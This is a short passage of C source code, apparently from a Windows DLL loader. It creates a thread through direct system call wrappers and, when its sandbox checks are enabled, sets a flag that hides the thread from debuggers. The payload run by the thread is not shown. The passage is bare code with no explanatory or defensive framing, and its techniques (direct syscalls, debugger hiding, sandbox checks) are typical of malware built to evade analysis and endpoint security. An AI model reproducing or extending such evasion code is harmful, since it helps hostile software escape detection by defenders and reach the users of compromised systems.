    // 64-bit slots at zero (a bare 0 is an int, and the upper half of its slot would be whatever was there before)
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(&hThread, THREAD_ALL_ACCESS, NULL, NtCurrentProcess(), (PVOID)(ULONG_PTR)WlGrandparentThread, NULL,
                                        (ULONG_PTR)(WL_SANDBOX_CHECKS ? THREAD_CREATE_FLAGS_HIDE_FROM_DEBUGGER : 0),
                                        (ULONG_PTR)0, (ULONG_PTR)0, (ULONG_PTR)0, NULL);
    if (NT_SUCCESS(ntStatus))
    {
        INITIALIZE_SYSCALL(scClose);
        (VOID)INVOKE_SYSCALL(hThread);
    }

    return TRUE;
}
#endif
#endif // WL_IS_DLL

